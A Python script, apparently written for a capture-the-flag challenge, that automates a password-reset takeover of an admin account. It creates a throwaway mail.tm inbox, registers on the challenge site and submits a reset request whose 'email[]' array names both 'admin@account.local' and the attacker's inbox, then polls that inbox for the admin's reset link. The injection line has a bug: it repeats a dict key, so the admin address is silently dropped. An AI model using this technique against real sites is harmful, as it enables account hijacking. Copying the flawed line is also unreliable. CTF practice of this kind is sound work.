"""mail.tm inbox + challenge array-reset test (with 429 backoff and creds saved)."""

from __future__ import annotations

import json
import secrets
import string
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://80-ebf9af88-e824-459d-89c7-b5b4757bdcb8.challenge.ctfplus.cn"
CREDS = "F:/ctf_agent/cache/mailtm.json"


def http(url: str, data=None, token: str | None = None, tries: int = 5, timeout: int = 25):
    body = json.dumps(data).encode() if data is not None else None
    last = None
    for attempt in range(tries):
        req = urllib.request.Request(url, data=body, method="POST" if data is not None else "GET")
        req.add_header("Content-Type", "application/json")
        if token:
            req.add_header("Authorization", "Bearer " + token)
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            last = exc
            if exc.code == 429:
                time.sleep(10 * (attempt + 1))
                continue
            raise
    raise last  # type: ignore[misc]


def form(url: str, fields: dict[str, str], cookies: dict[str, str] | None = None):
    body = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request(url, data=body, method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    if cookies:
        req.add_header("Cookie", "; ".join(f"{k}={v}" for k, v in cookies.items()))
    with urllib.request.urlopen(req, timeout=25) as resp:
        raw = resp.read().decode("utf-8", "replace")
        jar = {}
        for header in resp.headers.get_all("Set-Cookie") or []:
            part = header.split(";")[0]
            if "=" in part:
                k, v = part.split("=", 1)
                jar[k] = v
        return resp.status, raw, jar


def new_mailbox():
    domain = json.loads(http("https://api.mail.tm/domains")[1])["hydra:member"][0]["domain"]
    address = "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(10)) + "@" + domain
    password = secrets.token_urlsafe(12)[:16]
    status, raw = http("https://api.mail.tm/accounts", {"address": address, "password": password})
    if status not in (200, 201):
        raise SystemExit(f"account create failed: {status} {raw[:200]}")
    token = json.loads(http("https://api.mail.tm/token", {"address": address, "password": password})[1])["token"]
    return address, password, token


def main() -> int:
    address, password, token = new_mailbox()
    print("mailbox:", address)
    with open(CREDS, "w", encoding="utf-8") as fh:
        json.dump({"address": address, "password": password, "token": token}, fh, indent=2)

    pw = "Passw0rd!" + secrets.token_hex(4)
    status, raw, jar = form(f"{BASE}/register", {"email": address, "password": pw})
    print("register:", status)
    status, raw, jar2 = form(f"{BASE}/login", {"email": address, "password": pw}, jar)
    jar.update(jar2)
    print("login:", status)

    status, raw, _ = form(f"{BASE}/forgot", {"email[]": "admin@account.local", "email[]": address}, jar)
    print("forgot(array admin+self):", status)
    time.sleep(2)
    status, raw, _ = form(f"{BASE}/forgot", {"email": address}, jar)
    print("forgot(self):", status)

    for attempt in range(24):
        time.sleep(10)
        try:
            status, raw = http("https://api.mail.tm/messages", token=token)
            msgs = json.loads(raw)["hydra:member"]
        except Exception as exc:
            print(f"poll {attempt}: error {exc}")
            continue
        print(f"poll {attempt}: {len(msgs)} message(s)")
        for msg in msgs:
            detail = json.loads(http("https://api.mail.tm/messages/" + msg["id"], token=token)[1])
            print("subject:", detail.get("subject"))
            print("text:", (detail.get("text") or "")[:800])
            print("html:", " ".join(detail.get("html") or [])[:800])
        if msgs:
            return 0
    print("no mail after ~4 minutes")
    return 1


if __name__ == "__main__":
    sys.exit(main())
